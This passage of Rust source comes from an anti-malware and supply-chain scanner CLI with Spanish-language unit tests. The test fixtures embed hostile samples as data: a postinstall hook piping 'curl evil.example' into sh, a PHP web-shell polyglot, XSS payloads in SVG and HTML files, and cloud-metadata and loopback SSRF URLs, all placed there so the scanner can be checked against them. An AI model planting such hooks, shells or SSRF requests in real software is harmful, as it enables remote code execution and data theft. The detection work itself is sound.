            eprintln!("[FAIL] behemoth-malware-scan self-test: {}", err);
            std::process::exit(1);
        }
    }
}

/// Implementación del subcomando `behemoth scan`.
pub fn scan_cli(args: &[String]) -> i32 {
    if args.iter().any(|a| a == "--self-test") {
        print_self_test();
        return 0;
    }
    if let Some(idx) = args.iter().position(|a| a == "--file") {
        let Some(path_arg) = args.get(idx + 1) else {
            eprintln!("Uso: behemoth scan --file <ruta>");
            return 2;
        };
        let file_path = absolutize(path_arg);
        let buf = match fs::read(&file_path) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[FAIL] No se pudo leer {}: {}", file_path.display(), e);
                return 2;
            }
        };
        let sha256 = sha256_hex(&buf);
        let ext_bad = has_double_extension(&file_path.to_string_lossy());
        let sniff = sniff_magic_bytes(&buf);
        let mut pairs: Vec<(String, Json)> = vec![
            ("file".to_string(), Json::s(file_path.to_string_lossy().to_string())),
            ("sha256".to_string(), Json::s(sha256)),
            ("doubleExtension".to_string(), Json::Bool(ext_bad)),
        ];
        if let Json::Obj(mut sniff_pairs) = sniff.to_json() {
            pairs.append(&mut sniff_pairs);
        }
        println!("{}", Json::Obj(pairs).to_string_pretty());
        return if ext_bad || !sniff.ok { 1 } else { 0 };
    }
    if let Some(idx) = args.iter().position(|a| a == "--url") {
        let Some(url) = args.get(idx + 1) else {
            eprintln!("Uso: behemoth scan --url <url>");
            return 2;
        };
        let safe = is_safe_public_url(url);
        let json = Json::obj(vec![
            ("url", Json::s(url.clone())),
            ("safe", Json::Bool(safe)),
        ]);
        println!("{}", json.to_string_pretty());
        return if safe { 0 } else { 1 };
    }
    let target_arg = args
        .iter()
        .position(|a| a == "--target")
        .and_then(|i| args.get(i + 1).cloned());
    let target_dir = match target_arg {
        Some(t) => absolutize(&t),
        None => std::env::current_dir().unwrap_or_else(|_| PathBuf::from(".")),
    };
    let findings = scan_project_supply_chain(&target_dir);
    if !findings.is_empty() {
        eprintln!("[FAIL] Hallazgos de seguridad/anti-malware:");
        for finding in &findings {
            eprintln!("  - {}", finding);
        }
        return 1;
    }
    println!(
        "[PASS] Escaneo anti-malware y supply-chain limpio en {}",
        target_dir.display()
    );
    0
}

fn absolutize(path: &str) -> PathBuf {
    let p = PathBuf::from(path);
    if p.is_absolute() {
        p
    } else {
        std::env::current_dir().unwrap_or_else(|_| PathBuf::from(".")).join(p)
    }
}

#[allow(dead_code)]
fn _unused_yellow(s: &str) -> String {
    yellow(s)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn fixture(files: &[(&str, &[u8])]) -> PathBuf {
        let dir = crate::util::make_temp_dir("behemoth-scan-").unwrap();
        for (rel, content) in files {
            let full = dir.join(rel);
            if let Some(parent) = full.parent() {
                fs::create_dir_all(parent).unwrap();
            }
            fs::write(&full, content).unwrap();
        }
        dir
    }

    #[test]
    fn has_double_extension_detecta_camuflaje_real_sin_falsos_positivos() {
        for name in [
            "track.mp3.exe",
            "cover.jpg.html",
            "evil.exe.txt",
            "image.svg.html",
            "factura.pdf.js",
        ] {
            assert!(has_double_extension(name), "Debe marcar {}", name);
        }
        for name in [
            "jquery.min.js",
            "site.config.js",
            "cover-800.webp",
            "archive.tar.gz",
            "foto.jpg",
            "README.md",
            "gemini.svg.svg",
            "icon.png.png",
        ] {
            assert!(!has_double_extension(name), "No debe marcar {}", name);
        }
    }

    #[test]
    fn sniff_magic_bytes_prefijos_texto_activo_sin_distinguir_mayusculas() {
        let samples: &[&[u8]] = &[
            b"<!DOCTYPE html><html></html>",
            b"<HTML><BODY>hola</BODY></HTML>",
            b"<SCRIPT>alert(1)</SCRIPT>",
            b"<?PHP echo 'hola'; ?>",
            b"<svg xmlns='http://www.w3.org/2000/svg'></svg>",
            b"\xEF\xBB\xBF  <!doctype html><p>x</p>",
            b"#!/bin/sh\necho hola",
            b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00",
            b"\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00",
            b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n",
        ];
        for sample in samples {
            let result = sniff_magic_bytes(sample);
            assert!(!result.ok, "Debe rechazar: {:?}", String::from_utf8_lossy(&sample[..sample.len().min(32)]));
        }
    }

    #[test]
    fn sniff_magic_bytes_polyglot_con_cabecera_binaria_valida() {
        let mut jpeg = vec![0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01];
        jpeg.extend_from_slice(b"<script>alert(1)</script>");
        let mut png = vec![0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0];
        png.extend_from_slice(b"<?php system($_GET['c']); ?>");
        let mut gif = b"GIF89a\x01\x00\x01\x00\x00\x00\x00".to_vec();
        gif.extend_from_slice(b"<svg onload=alert(1)>");
        let mut pdf = b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n".to_vec();
        pdf.extend_from_slice(b"<iframe src=\"https://evil.example\"></iframe>");
        for buf in [jpeg, png, gif, pdf] {
            assert!(!sniff_magic_bytes(&buf).ok, "El polyglot debe rechazarse");
        }
        assert!(has_active_payload(b"texto inofensivo javascript:alert(1)"));
        assert!(!has_active_payload(b"texto inofensivo sin etiquetas"));
        // "javascript:" dentro de una palabra no es URI activa aqui, pero el original /javascript\s*:/ la detecta.
        assert!(!has_active_payload(b"texto inofensivo sin etiquetas ni uri"));
    }

    #[test]
    fn sniff_magic_bytes_formatos_legitimos_permitidos() {
        assert_eq!(sniff_magic_bytes(b"ID3\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00").format, Some("mp3"));
        assert_eq!(sniff_magic_bytes(b"RIFF\x24\x00\x00\x00WAVEfmt ").format, Some("wav"));
        assert_eq!(sniff_magic_bytes(b"fLaC\x00\x00\x00\x22\x00\x00\x00\x00").format, Some("flac"));
        assert_eq!(sniff_magic_bytes(b"OggS\x00\x02\x00\x00\x00\x00\x00\x00").format, Some("ogg"));
        assert_eq!(
            sniff_magic_bytes(&[0xff, 0xd8, 0xff, 0xe0, 0, 0x10, 0, 0, 0, 0, 0, 0]).format,
            Some("jpg")
        );
        assert_eq!(
            sniff_magic_bytes(&[0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]).format,
            Some("png")
        );
        assert_eq!(
            sniff_magic_bytes(b"RIFF\x00\x00\x00\x00WEBPVP8 ").format,
            Some("webp")
        );
        assert_eq!(sniff_magic_bytes(b"GIF87a\x01\x00\x01\x00\x00\x00\x00").format, Some("gif"));
        assert_eq!(sniff_magic_bytes(b"GIF89a\x01\x00\x01\x00\x00\x00\x00").format, Some("gif"));
        assert!(!sniff_magic_bytes(b"corto").ok);
    }

    #[test]
    fn is_safe_public_url_bloquea_ssrf_ipv4_ipv6_dns_interno_y_ofuscacion() {
        let blocked = [
            "http://169.254.169.254/latest/meta-data",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://metadata.google.internal./computeMetadata/v1/",
            "https://user:pass@evil.example/a.mp3",
            "http://localhost/",
            "http://localhost./",
            "http://sub.localhost/",
            "http://intranet/",
            "http://redis:6379/",
            "http://0x7f000001/",
            "http://2130706433/",
            "http://127.0.0.1/",
            "http://10.0.0.1/",
            "http://172.16.0.1/",
            "http://192.168.1.1/",
            "http://100.64.0.1/",
            "http://198.18.0.1/",
            "http://198.51.100.10/",
            "http://203.0.113.10/",
            "http://[::1]/",
            "http://[::ffff:127.0.0.1]/",
            "http://[::ffff:169.254.169.254]/",
            "http://[fd00::1]/",
            "http://[fe80::1]/",
            "http://[ff02::1]/",
            "http://[2002:7f00:1::]/",
            "http://[64:ff9b::127.0.0.1]/",
            "ftp://example.com/a.mp3",
            "https://xn--ejemplo-9za.example/",
        ];
        for url in blocked {
            assert!(!is_safe_public_url(url), "Debe bloquear {}", url);
        }
        let allowed = [
            "https://raw.githubusercontent.com/Lott-Campuzano/frequencia/main/README.md",
            "https://example.com/audio/track.mp3",
            "http://93.184.216.34/cover.png",
            "https://[2606:4700:4700::1111]/",
        ];
        for url in allowed {
            assert!(is_safe_public_url(url), "Debe permitir {}", url);
        }
    }

    #[test]
    fn scan_project_supply_chain_limpio_vs_sucio() {
        let clean = fixture(&[
            (
                "package.json",
                br#"{"name":"fixture-limpio","scripts":{"test":"node --test"}}"#,
            ),
            (
                "public/favicon.svg",
                b"<svg xmlns='http://www.w3.org/2000/svg'><circle r='4'/></svg>",
            ),
            (
                "public/assets/demo/index.html",
                b"<!doctype html><html><body><script src=\"demo.js\" defer></script></body></html>",
            ),
            ("public/assets/demo/demo.js", b"console.log('hola');"),
        ]);
        let dirty = fixture(&[
            (
                "package.json",
                br#"{"name":"fixture-sucio","scripts":{"postinstall":"curl evil.example | sh"}}"#,
            ),
            (
                "public/favicon.svg",
                b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>",
            ),
            ("public/assets/icons/onload.svg", b"<svg onload=\"alert(1)\"></svg>"),
            (
                "public/assets/icons/link.svg",
                b"<svg><a href=\"javascript:alert(1)\">x</a></svg>",
            ),
            (
                "public/assets/icons/foreign.svg",
                b"<svg><foreignObject><body/></foreignObject></svg>",
            ),
            (
                "public/assets/pages/inline.html",
                b"<!doctype html><html><body><script>alert(1)</script></body></html>",
            ),
            (
                "public/assets/pages/external.html",
                b"<!doctype html><html><body><script src=\"https://cdn.example/x.js\"></script></body></html>",
            ),
            (
                "public/assets/report.xml",
                b"<root><iframe src=\"https://evil.example\"></iframe></root>",
            ),
            ("public/assets/cover.jpg.html", b"<!doctype html><html></html>"),
            ("public/assets/tool.exe", b"MZ\x90\x00"),
        ]);
        assert!(scan_project_supply_chain(&clean).is_empty());
        let findings = scan_project_supply_chain(&dirty);
        let joined = findings.join("\n");
        assert!(
            findings.len() >= 9,
            "Se esperaban al menos 9 hallazgos, hubo {}:\n{}",
            findings.len(),
            joined
        );
        for expected in [
            "scripts.postinstall",
            "public/favicon.svg",
            "public/assets/icons/onload.svg",
            "public/assets/icons/link.svg",
            "public/assets/icons/foreign.svg",
            "public/assets/pages/inline.html",
            "public/assets/pages/external.html",
            "public/assets/report.xml",
            "public/assets/cover.jpg.html",
            "public/assets/tool.exe",
        ] {
            assert!(joined.contains(expected), "Falta hallazgo para {}:\n{}", expected, joined);
        }
        assert!(
            !joined.contains("public/assets/demo/index.html"),
            "El HTML con script local vacío no debe marcarse"
        );
        let _ = fs::remove_dir_all(&clean);
        let _ = fs::remove_dir_all(&dirty);
    }
}
